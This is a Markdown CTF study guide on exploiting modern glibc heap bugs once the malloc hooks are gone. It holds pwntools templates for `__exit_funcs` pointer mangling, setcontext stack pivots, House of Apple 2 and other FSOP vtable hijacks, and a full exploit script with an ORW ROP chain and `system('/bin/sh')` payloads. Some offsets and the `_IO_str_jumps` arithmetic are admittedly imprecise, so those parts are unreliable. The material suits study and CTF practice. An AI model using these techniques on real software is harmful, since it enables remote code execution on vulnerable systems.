# Modern glibc Exploitation (≥ 2.34) — Post-`__malloc_hook` Era

> glibc 2.34 (Aug 2021) **removed `__malloc_hook`, `__free_hook`, `__realloc_hook`, `__memalign_hook`**. Every CTF heap writeup pre-2022 ends with "overwrite __free_hook with system" — that no longer works. This file covers the new arsenal: `__exit_funcs`, `tls_dtor_list`, setcontext, FSOP House-of-Apple2/Cat/Banana, IO_str_jumps abuse, ld.so primitives.
> CTF reality: as of 2024+, almost every CTF binary uses glibc 2.34+. Master this file or you can't pop modern challenges.
> **Beginner path**: read §0–§2 once, then focus on §3 (`__exit_funcs`) and §4 (setcontext) — those solve 70% of modern challenges. §5–§7 (FSOP house-of-*) for harder ones.

---

## 0. The mental model

You have arbitrary write (from tcache poison, FSB, etc.) and libc leak. You need RCE. **Where do you write?**

Pre-2.34: `__free_hook` = libc.symbols['__free_hook']; write `system`; free a chunk containing `/bin/sh`. Done.

Post-2.34: those symbols still EXIST in the binary but are no longer called. Writing to them = nothing. You need new targets.

### Modern target hierarchy (try in order):

1. **`__exit_funcs`** — encrypted callback list; ROL/XOR pointer with `pointer_guard`. Triggered on `exit()`.
2. **`tls_dtor_list`** — TLS destructors; same encryption.
3. **`_IO_2_1_stdout_` / `_IO_2_1_stdin_` vtable** — FSOP, triggered on next `puts`/`printf`/`fwrite`.
4. **setcontext+61 gadget** — universal "set all registers from rdx" — combine with arbitrary write.
5. **`_rtld_global._dl_load_lock`** — dynamic linker callback.
6. **stdout `_IO_write_base` / `_IO_buf_base`** — leak (not RCE).

---

## 1. Glibc version checks

```bash
# Which version?
strings ./libc.so.6 | grep "GNU C Library"
# → "GNU C Library (GNU libc) stable release version 2.34"

./libc.so.6
# Output: "GNU C Library (GNU libc) stable release version 2.35"
```

In Python:
```python
libc = ELF('./libc.so.6')
print(b'GNU C Library' in libc.read(0, 0x100000))   # crude check
# Better:
import subprocess
out = subprocess.run(['./libc.so.6'], capture_output=True).stdout
```

Key version markers:
- **2.26**: tcache added
- **2.29**: tcache key (anti-double-free)
- **2.31**: tcache stash unlink fixed
- **2.32**: safe-linking
- **2.34**: `__malloc_hook` / `__free_hook` REMOVED ⭐⭐⭐
- **2.35+**: minor refinements

---

## 2. Why `__free_hook` was removed

Security-wise, `__malloc_hook`/`__free_hook` were function pointers in writable libc memory. Any heap exploit ending in arbitrary write → write to hook → done. Too easy.

glibc 2.34 made them call-sites that no longer dispatch through hooks. The symbols are kept for binary compatibility but are inert.

**Bypass philosophy**: find OTHER function pointers in libc that ARE called. They're more encrypted/scattered, but they exist.

---

## 3. `__exit_funcs` ⭐⭐⭐

`exit()` walks a linked list of cleanup callbacks. Each entry has a function pointer.

### 3.1 The structure

```c
struct exit_function {
    long int flavor;            // ef_at, ef_on, ef_cxa (= 4)
    union {
        void (*at)(void);
        struct { void (*fn)(int, void*); void *arg; } on;
        struct { void (*fn)(void*, int); void *arg; void *dso_handle; } cxa;
    };
};

struct exit_function_list {
    struct exit_function_list *next;
    size_t idx;
    struct exit_function fns[32];
};

extern struct exit_function_list initial;
extern struct exit_function_list *__exit_funcs;
```

### 3.2 PTR_MANGLE encryption

The function pointer is stored **encrypted**:

```c
encrypted = ROL(real_ptr, 0x11) XOR fs:[0x30]
```

`fs:0x30` is `pointer_guard` — a random per-process value stored in TLS.

To call your function on exit, you must:
1. Leak `pointer_guard`.
2. Compute `encrypted_ptr = ROL(your_func, 0x11) XOR pointer_guard`.
3. Write a fake `exit_function` entry into `__exit_funcs`.

### 3.3 Leaking `pointer_guard`

`fs:0x30` lives in TLS, which is mmap'd at a known offset from libc on glibc 2.34+ (actually, not always — depends on layout).

**Methods**:
- Format string `%p` deep enough to find a stack pointer that points to TLS. Then read offset 0x30.
- `pthread_self()` returns the address of TLS for current thread. Subtract 0x700 ≈ start of TLS.
- Heap-stored pointers sometimes leak.
- `_IO_2_1_stderr_._lock` is a pointer to TLS (sometimes).
- ASLR not in effect → `pointer_guard` is FIXED across runs (extremely rare; usually random per run).

```python
# If you have format string %p, walk stack to find a stack address.
# Then read offset 0x28 from that stack base (rough heuristic).
```

### 3.4 PTR_MANGLE / PTR_DEMANGLE in code

```c
#define PTR_MANGLE(var) \
  asm("rol $0x11, %0\n\t" \
      "xor %fs:0x30, %0" \
      : "=r" (var) : "0" (var))

#define PTR_DEMANGLE(var) \
  asm("xor %fs:0x30, %0\n\t" \
      "ror $0x11, %0" \
      : "=r" (var) : "0" (var))
```

In Python:
```python
def ptr_mangle(ptr, guard):
    return ((ptr << 0x11) | (ptr >> (64 - 0x11))) & 0xffffffffffffffff ^ guard
def ptr_demangle(ptr, guard):
    x = ptr ^ guard
    return ((x >> 0x11) | (x << (64 - 0x11))) & 0xffffffffffffffff
```

### 3.5 Constructing a fake `__exit_funcs` entry

```python
# After: arbitrary write primitive at writable libc address
# Pretend tx points to __exit_funcs

# initial.idx must be > 0 (so it has an entry)
# initial.fns[0].flavor = 4 (ef_cxa)
# initial.fns[0].cxa.fn = mangled_pointer_to_system
# initial.fns[0].cxa.arg = address_of_/bin/sh
# initial.fns[0].cxa.dso_handle = 0  (anything; not checked)

initial = libc.symbols['__exit_funcs'] - 8        # __exit_funcs points to initial; struct starts 8 before
# Actually: initial is the struct; __exit_funcs is pointer-to-it.

mangled_system = ptr_mangle(libc.symbols['system'], pointer_guard)

# Write at: initial + offsetof(idx)
# struct layout (64-bit):
#   next:     offset 0  (8 bytes)
#   idx:      offset 8  (8 bytes)
#   fns[0]:   offset 16
#     flavor: 16 (8 bytes)
#     union:  24 (24 bytes)
#       cxa: fn=24, arg=32, dso=40

write(initial + 8, 1)                                              # idx = 1
write(initial + 16, 4)                                              # flavor = ef_cxa
write(initial + 24, mangled_system)                                 # fn
write(initial + 32, next(libc.search(b'/bin/sh\x00')))              # arg
# dso_handle (offset 40) can be anything
```

Trigger via `exit()` — many programs naturally call `exit()` at end; or you induce a clean termination.

### 3.6 Simplified: overwrite `initial` directly

If `__exit_funcs` (the pointer) is at a writable libc address, you can repoint it at a fake struct YOU control on the heap or stack.

```python
# Build fake exit_function_list at attacker-controlled addr
fake_addr = bss + 0x400
fake = b''
fake += p64(0)                                                       # next = NULL
fake += p64(1)                                                       # idx = 1
fake += p64(4)                                                       # flavor = 4
fake += p64(mangled_system)                                         # fn
fake += p64(next(libc.search(b'/bin/sh\x00')))                       # arg
# dso_handle implicit (or 0)

# Write fake to fake_addr
write(fake_addr, fake)

# Overwrite __exit_funcs pointer
write(libc.symbols['__exit_funcs'], fake_addr - 8)                   # because list members start with next/idx
```

---

## 4. setcontext gadget — the universal bootstrap ⭐⭐⭐

`setcontext(ucontext_t *ucp)` restores **all** registers from a 936-byte struct. The function is ~210 bytes; the relevant code is at `setcontext+0x35` or so. It does:

```
mov rsp, [rdx + 0xa0]    ; restore stack
mov rbx, [rdx + 0x80]
mov rbp, [rdx + 0x78]
mov r12-r15, ...
mov rsi, [rdx + 0x70]
mov rdi, [rdx + 0x68]
mov rax, [rdx + 0x98]    ; actually for the return value
mov rcx, [rdx + 0x88]
mov rdx, [rdx + 0x90]    ; rdx is restored last
jmp [stored_rip]
```

The exact byte offset of "the setcontext gadget" varies per glibc — usually `setcontext + 0x35` to `setcontext + 0x3d`. Find with:

```bash
objdump -d ./libc.so.6 | grep -A 50 "<setcontext>"
# Find the "mov rsp,QWORD PTR [rdx+0xa0]" instruction
```

### 4.1 Why it's universal

With `setcontext` you can:
- Pivot rsp to any address (→ start a ROP chain).
- Set all 6 arg registers + rip in one step.
- Bypass tiny ROP windows (you only need ONE call to setcontext + arbitrary write to fake ucontext).

### 4.2 The ucontext_t layout (relevant fields)

```
offset  field
0x00    flags
0x08    link
0x10    stack_t ss
0x28    uc_mcontext.gregs[0]  = R8
0x30    gregs[1]  = R9
0x38    gregs[2]  = R10
0x40    gregs[3]  = R11
0x48    gregs[4]  = R12
0x50    gregs[5]  = R13
0x58    gregs[6]  = R14
0x60    gregs[7]  = R15
0x68    gregs[8]  = RDI
0x70    gregs[9]  = RSI
0x78    gregs[10] = RBP
0x80    gregs[11] = RBX
0x88    gregs[12] = RDX
0x90    gregs[13] = RAX
0x98    gregs[14] = RCX
0xa0    gregs[15] = RSP
0xa8    gregs[16] = RIP
0xb0    gregs[17] = EFL (flags)
```

### 4.3 Calling setcontext (the challenge)

You need to call `setcontext` with `rdx` pointing at your fake ucontext. Two paths:

**Path A: via a function call where you control rdx already** — rare.

**Path B: via FSOP** — the most common. House of Apple 2 ends with `_IO_obstack_jumps` or similar calling `setcontext(rdx)` where rdx is a member of the IO_FILE struct.

### 4.4 setcontext sequel: `setcontext+61` (or +35) variant

The "+61" name refers to the offset where the gadget starts (skipping the function prologue). On modern glibc, often it's `+0x35`:

```python
# Find programmatically
setcontext = libc.symbols['setcontext']
# Look for "mov rsp,QWORD PTR [rdx+0xa0]"
data = libc.read(setcontext, 0x100)
for off in range(0, 0x100, 1):
    # x86_64 encoding: 48 8b a2 a0 00 00 00
    if data[off:off+7] == b'\x48\x8b\xa2\xa0\x00\x00\x00':
        setcontext_gadget = setcontext + off
        break
```

### 4.5 Full ROP-via-setcontext template

```python
# Pre: arbitrary write primitive at bss + offsets

# Build fake ucontext
ucontext_addr = bss + 0x400
new_rsp       = bss + 0x200     # where the ROP chain lives
new_rip       = ret_gadget      # `ret` — pops first chain element

ucontext = bytearray(0x200)
ucontext[0xa0:0xa8] = p64(new_rsp)
ucontext[0xa8:0xb0] = p64(new_rip)
# Optionally set rdi/rsi/rdx for the first call
ucontext[0x68:0x70] = p64(rdi_for_first_call)

# Write ucontext to memory
write(ucontext_addr, ucontext)

# Write ROP chain at new_rsp
rop_chain = b''
rop_chain += p64(pop_rdi) + p64(flag_str)
rop_chain += p64(pop_rsi) + p64(0)
rop_chain += p64(pop_rax) + p64(2)
rop_chain += p64(syscall)
# ... rest of ORW

write(new_rsp, rop_chain)

# Now jump to setcontext_gadget with rdx = ucontext_addr
# This requires another gadget like "mov rdx, X; jmp setcontext+61"
# Or use FSOP path (next section) where rdx is the IO_FILE itself
```

### 4.6 setcontext + FSOP combo (the modern endgame)

`_IO_obstack_jumps` table has functions that call user-controlled functions with `rdx` derived from the IO_FILE struct. By poisoning stdout's vtable to this table and crafting the IO_FILE fields, you can land `setcontext(your_ucontext)` cleanly.

See §6 "House of Apple 2".

---

## 5. FSOP — File Stream Oriented Programming (the modern way)

`_IO_FILE` is the C `FILE` struct. Three primary instances exist in libc: `_IO_2_1_stdin_`, `_IO_2_1_stdout_`, `_IO_2_1_stderr_`. They're accessed via `stdin`, `stdout`, `stderr` pointers.

Each `_IO_FILE` has a vtable pointer. Calls like `puts`, `printf`, `fwrite` dispatch through the vtable.

### 5.1 vtable validation (since 2.24)

Glibc checks that `_IO_FILE->vtable` is within the `_IO_vtables` section. If not, abort.

Bypass: use vtables WITHIN `_IO_vtables` that point to functions doing OTHER things — e.g., `_IO_str_jumps`, `_IO_obstack_jumps`, `_IO_wfile_jumps`. These are valid vtables; they just behave specially.

### 5.2 The `_IO_FILE` struct layout (relevant fields)

```c
struct _IO_FILE {
    int _flags;                  // 0x00
    char *_IO_read_ptr;          // 0x08
    char *_IO_read_end;          // 0x10
    char *_IO_read_base;         // 0x18
    char *_IO_write_base;        // 0x20
    char *_IO_write_ptr;         // 0x28
    char *_IO_write_end;         // 0x30
    char *_IO_buf_base;          // 0x38
    char *_IO_buf_end;           // 0x40
    char *_IO_save_base;         // 0x48
    char *_IO_backup_base;       // 0x50
    char *_IO_save_end;          // 0x58
    void *_markers;              // 0x60
    struct _IO_FILE *_chain;     // 0x68
    int _fileno;                 // 0x70
    int _flags2;                 // 0x74
    long _old_offset;            // 0x78
    unsigned short _cur_column;  // 0x80
    char _vtable_offset;
    char _shortbuf[1];
    void *_lock;                 // 0x88
    long _offset;                // 0x90
    void *_codecvt;              // 0x98 (formerly _mode)
    void *_wide_data;            // 0xa0 ⭐ key field
    void *_freeres_list;
    void *_freeres_buf;
    size_t _freeres_buf_len;
    int _mode;                   // 0xc0
    char _unused2[0x14];
};
struct _IO_FILE_plus {
    struct _IO_FILE file;
    const struct _IO_jump_t *vtable;   // 0xd8 ⭐
};
```

### 5.3 `_wide_data` — NOT vtable-validated

```c
struct _IO_wide_data {
    wchar_t *_IO_read_ptr;
    // ... same layout as _IO_FILE but for wide chars ...
    const struct _IO_jump_t *_wide_vtable;   // offset 0xe0 ⭐ NOT VALIDATED
};
```

This is the key insight for **House of Apple 2**: while the main vtable is validated, `_wide_data->_wide_vtable` is NOT. Overwrite that → call arbitrary function.

---

## 6. House of Apple 2 — the modern FSOP attack ⭐⭐⭐

The most CTF-relevant FSOP technique for glibc 2.27+.

### 6.1 Concept

1. Get arbitrary write at `_IO_2_1_stdout_`.
2. Set `_flags` to make `puts`/`fwrite` go through the wide-mode path.
3. Set `_wide_data` to point at a fake `_IO_wide_data` struct (in heap or .bss).
4. Set `_wide_data->_wide_vtable` to a fake vtable.
5. In fake vtable, place pointers to `setcontext+gadget` (or `system`).
6. Trigger via any output call (next `puts`).

### 6.2 The fake setup

```python
# Fake _IO_wide_data + fake_wide_vtable
fake_wide_data_addr = bss + 0x100
fake_vtable_addr    = bss + 0x200

# fake wide_data (only key fields)
fake_wide_data  = b'\x00' * 0xe0
fake_wide_data += p64(fake_vtable_addr)                  # _wide_vtable

# fake vtable: pointer to setcontext_gadget at offset 0x68
fake_vtable  = b'\x00' * 0x68
fake_vtable += p64(libc.symbols['setcontext'] + 0x35)    # the "+61" gadget
# add more entries if needed

# Write them
write(fake_wide_data_addr, fake_wide_data)
write(fake_vtable_addr, fake_vtable)

# Now: overwrite stdout._wide_data to point at fake_wide_data
stdout = libc.symbols['_IO_2_1_stdout_']
write(stdout + 0xa0, fake_wide_data_addr)

# Overwrite _flags to enable wide mode
write(stdout, 0x800)                                     # _IO_LINKED | other flags

# Overwrite stdout's main vtable to point inside _IO_wfile_jumps
# (so that next call ends up in wide-path code that calls _wide_vtable)
write(stdout + 0xd8, libc.symbols['_IO_wfile_jumps'])

# Trigger any output: puts("x");
# That will: walk wide path → call fake_vtable->fn → setcontext gadget → ucontext takes over
```

### 6.3 Combine with setcontext

The setcontext gadget needs `rdx` to point at ucontext. When called through FSOP, `rdx` is the IO_FILE itself by libc's stream-handling code — perfect, just write your fake ucontext OVER stdout (or chain via _wide_data).

```python
# Place ucontext fields directly inside _IO_2_1_stdout_ struct
# Then when setcontext is called with rdx=&stdout, it reads ucontext from there
```

### 6.4 Practical pwntools template

```python
def house_of_apple2(arb_write, stdout, libc, ucontext_rsp, ucontext_rip):
    """
    arb_write: function(addr, data) - your arbitrary write primitive
    stdout: address of _IO_2_1_stdout_
    libc: ELF object with .address set
    """
    setcontext = libc.symbols['setcontext'] + 0x35

    fake_wide_data = stdout + 0xe0          # carve space inside stdout itself
    # Actually use a heap address for cleanness:
    # fake_wide_data = heap_addr

    # Build fake ucontext in fake_wide_data
    ucx = bytearray(0x100)
    ucx[0xa0:0xa8] = p64(ucontext_rsp)
    ucx[0xa8:0xb0] = p64(ucontext_rip)
    # ...

    arb_write(fake_wide_data, ucx)

    # Fake vtable: pointer at offset 0x68 = setcontext gadget
    fake_vt = b'\x00' * 0x68 + p64(setcontext)
    fake_vt_addr = stdout + 0xf0            # also carving inside stdout
    arb_write(fake_vt_addr, fake_vt)

    # Set _wide_data's _wide_vtable
    arb_write(fake_wide_data + 0xe0, fake_vt_addr)

    # Patch stdout
    arb_write(stdout, 0x800)                            # _flags
    arb_write(stdout + 0xa0, fake_wide_data)            # _wide_data
    arb_write(stdout + 0xd8, libc.symbols['_IO_wfile_jumps'])

    # Trigger next puts/printf/exit
```

### 6.5 House of Apple 1 vs 2

- **House of Apple 1**: triggers via specific arena flush during exit.
- **House of Apple 2**: triggers via wide-mode output. Most common in 2024 CTF.

---

## 7. House of Cat — for glibc 2.34+

Uses `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `_IO_switch_to_wget_mode` → ends in a setcontext-via-rdx call.

### 7.1 Setup

```python
# Conceptually:
# stdout->vtable = _IO_wfile_jumps - 0x18  (offset to land in _IO_wfile_overflow when "underflow" is dispatched)
# stdout->_flags = appropriate
# stdout->_wide_data = controlled fake _IO_wide_data
# inside _IO_wide_data: fields that ultimately let _IO_switch_to_wget_mode
#   pass rdx into setcontext

# See AngelBoy's "House of Cat" writeup for the exact field-level setup
```

Complex; specific offsets vary per glibc version. Use the AngelBoy template + adapt.

---

## 8. House of Banana — `_rtld_global` ⭐⭐

`_rtld_global._dl_load_lock` is a callback structure used by the dynamic linker. Modifying entries gives RCE via `dlclose()` or `dl_init()` callbacks.

### 8.1 The struct

```c
struct rtld_global {
    struct link_namespaces _dl_ns[16];
    // ...
};

struct link_namespaces {
    struct link_map *_ns_loaded;
    unsigned int _ns_nloaded;
    // ...
};

struct link_map {
    // dl_init / dl_fini call function pointers here
    ElfW(Addr) l_addr;
    char *l_name;
    // ...
    Elf64_Dyn *l_ld;
    struct link_map *l_next, *l_prev;
    // ...
};
```

### 8.2 Workflow

1. Overwrite `_rtld_global._dl_ns[0]._ns_loaded->l_next` to point at a fake `link_map` you crafted.
2. Trigger `exit()` (which calls `_dl_fini` → walks the list → calls function pointers).
3. Your fake `link_map` has a function pointer that points at `system` (or setcontext gadget).

Used when `__exit_funcs` is unreachable (no pointer_guard leak).

---

## 9. `tls_dtor_list` — for threaded programs ⭐

When the program uses pthreads, TLS destructors run on thread exit. Same PTR_MANGLE encryption as `__exit_funcs`.

### 9.1 The struct

```c
struct dtor_list {
    dtor_func func;                  // encrypted
    void *obj;                        // arg
    struct link_map *map;
    struct dtor_list *next;
};

__thread struct dtor_list *tls_dtor_list;
```

### 9.2 Workflow

1. Leak `pointer_guard` (same as §3.3).
2. Build fake `dtor_list` entry.
3. Overwrite `tls_dtor_list` (TLS variable — at `fs:[some offset]`).
4. Trigger pthread_exit / thread end.

---

## 10. `_IO_str_jumps` / `_IO_str_overflow` ⭐

When the main vtable check fires but you can point at `_IO_str_jumps` (still within `_IO_vtables` section):

```c
const struct _IO_jump_t _IO_str_jumps = {
    .__overflow = (void*) _IO_str_overflow,
    ...
};
```

`_IO_str_overflow` does:
```c
// pseudo-code
new_buf = (*((_IO_FILE*) fp->_s._allocate_buffer)) (fp->_IO_buf_end - fp->_IO_buf_base + 1)
```

So `fp->_s._allocate_buffer` (offset 0xe0 — same offset as `_wide_data`!) is called as a function. Set it to `system`, set the size calc to point at "/bin/sh" → `system("/bin/sh")`.

### 10.1 Setup

```python
# Overwrite stdout
write(stdout + 0xd8, libc.symbols['_IO_str_jumps'])                 # vtable
write(stdout + 0xe0, libc.symbols['system'])                         # _allocate_buffer
# Set _IO_buf_end and _IO_buf_base so the size computation results in "/bin/sh" address
binsh = next(libc.search(b'/bin/sh\x00'))
write(stdout + 0x40, binsh)                                          # _IO_buf_end
write(stdout + 0x38, binsh - 100)                                     # _IO_buf_base
# Size = binsh - (binsh - 100) + 1 = 101 — that's the size arg to "system", but actually we need
# the dispatched function to receive binsh — read the gadget chain carefully.

# Trigger: any output → _IO_str_overflow → system(binsh)
```

The precise math varies; consult AngelBoy's writeups.

---

## 11. Modern endgame template (post-2.34)

```python
#!/usr/bin/env python3
"""
Modern glibc post-2.34 heap-pwn template.
Assumes you have:
  - Arbitrary write primitive (from tcache poison, FSB, etc.)
  - Libc leak (libc.address set)
  - Heap leak (heap_base set)
"""
from pwn import *
context.binary = elf = ELF('./chal')
libc = ELF('./libc.so.6')

def arb_write(addr, data):
    """Your arbitrary write primitive."""
    # ... example: tcache poison then add ...
    pass

def conn():
    if args.REMOTE: return remote('target.ctf.com', 31337)
    return process('./chal')

io = conn()

# === STAGE 1: leak libc + heap ===
# (challenge-specific; e.g., unsorted bin leak + tcache fd leak)
libc.address = ...
heap_base    = ...

# === STAGE 2: pick attack ===

# Path A: __exit_funcs (need pointer_guard leak)
if False:
    pointer_guard = leak_pointer_guard()
    target = libc.symbols['__exit_funcs']
    # ... build fake exit_function entry ...
    arb_write(target, mangled)

# Path B: House of Apple 2 — most common
stdout = libc.symbols['_IO_2_1_stdout_']
setcontext_gadget = libc.symbols['setcontext'] + 0x35

# Place fake ucontext inside heap
fake_uctx = bss + 0x200
ucx = bytearray(0x200)
# ucontext.rsp = ROP chain location
new_rsp = bss + 0x400
ucx[0xa0:0xa8] = p64(new_rsp)
ucx[0xa8:0xb0] = p64(ret_gadget)            # any `ret` in libc
arb_write(fake_uctx, ucx)

# Place ORW ROP chain at new_rsp
rop = b''
rop += p64(pop_rdi) + p64(next(libc.search(b'flag\x00')))
rop += p64(pop_rsi) + p64(0)
rop += p64(libc.symbols['open'])
# fd = 3
rop += p64(pop_rdi) + p64(3)
rop += p64(pop_rsi) + p64(bss + 0x600)
rop += p64(pop_rdx) + p64(0x100)
rop += p64(libc.symbols['read'])
rop += p64(pop_rdi) + p64(1)
rop += p64(pop_rsi) + p64(bss + 0x600)
rop += p64(pop_rdx) + p64(0x100)
rop += p64(libc.symbols['write'])
arb_write(new_rsp, rop)

# Set up FSOP on stdout
fake_vtable = bss + 0x700
arb_write(fake_vtable + 0x68, p64(setcontext_gadget))

arb_write(stdout, p64(0x800))                          # _flags
arb_write(stdout + 0x20, p64(fake_uctx))               # something derivable to rdx
arb_write(stdout + 0xa0, p64(fake_uctx))               # _wide_data
arb_write(stdout + 0xd8, p64(libc.symbols['_IO_wfile_jumps']))

# === STAGE 3: trigger ===
# Cause exit() or next printf/puts
io.sendline(b'5')                                       # whatever causes output / exit

io.interactive()
```

---

## 12. Decision tree (modern glibc)

```
What glibc version?
├─ < 2.34 → use __free_hook / __malloc_hook (classic; see heap-glibc.md)
└─ ≥ 2.34 → modern targets:

Got pointer_guard leak?
├─ YES → write __exit_funcs entry (§3) or tls_dtor_list (§9)
└─ NO  → FSOP path (§5–§10)

FSOP path: which vtable is reachable?
├─ Generic stdout/stdin/stderr → House of Apple 2 (§6)
├─ Specifically wide-mode setup → House of Cat (§7)
├─ _IO_str_jumps direct → §10
└─ rtld_global writable → House of Banana (§8)

Final RCE primitive in each:
├─ Arbitrary call: system("/bin/sh")
├─ Set all regs: setcontext → ORW ROP
└─ Direct exec: execveat / memfd_create chains
```

---

## 13. Common gotchas

- **`__free_hook` writes DO NOTHING on 2.34+** — verify glibc version FIRST.
- **PTR_MANGLE rotates 0x11 bits**, not 0x10. Common error.
- **`pointer_guard` is at `fs:0x30`** — same location as `stack_chk_guard` (canary) at `fs:0x28`. Don't confuse.
- **Pointer guard differs from stack canary.** Both are TLS-resident but different fields.
- **setcontext offset varies per glibc**: 2.27 = setcontext+53, 2.34+ = setcontext+61 sometimes, 2.35+ may differ. Find programmatically.
- **`_wide_data` is at offset 0xa0 of _IO_FILE.** Memorize.
- **vtable is at offset 0xd8** in `_IO_FILE_plus`.
- **`_wide_vtable` is at offset 0xe0 of `_IO_wide_data`.**
- **Don't overwrite stdout when output is happening** — chicken-and-egg. Write all fields, THEN trigger next output.
- **FSOP requires the right `_flags`** — too restrictive, no dispatch; too loose, wrong code path. House-of-X tutorials specify exact values per glibc.
- **For 2.34+: `__libc_argv` and `__environ` are still accessible** — could be useful for misc leaks.
- **For statically-linked binaries**: most libc internals don't exist. Use other techniques.

---

## 14. Sources

- **AngelBoy / HITCON Training — modern heap (Chinese)** — best modern FSOP material.
- **kylebot blog "How to Bypass Glibc Mitigations"** — clear writeups.
- **0xTRY blog** — Apple/Cat/Banana writeups.
- **bata24's FSOP gef plugin** — for inspection.
- **how2heap "houses" folder** — has post-2.34 examples.
- **PR0CESS's "Glibc-2.34 introduction" writeups**.
- **2024+ CTF writeups** (DiceCTF, SekaiCTF, RealWorld, N1CTF) — modern challenges.

---

**Print this. Drill the §4 setcontext + §6 House of Apple 2 templates. The vast majority of post-2.34 CTF heap pwns end here. `__exit_funcs` (when guard leakable) and House of Apple 2 (always available with libc leak) are the two roads — pick whichever your primitives reach.**
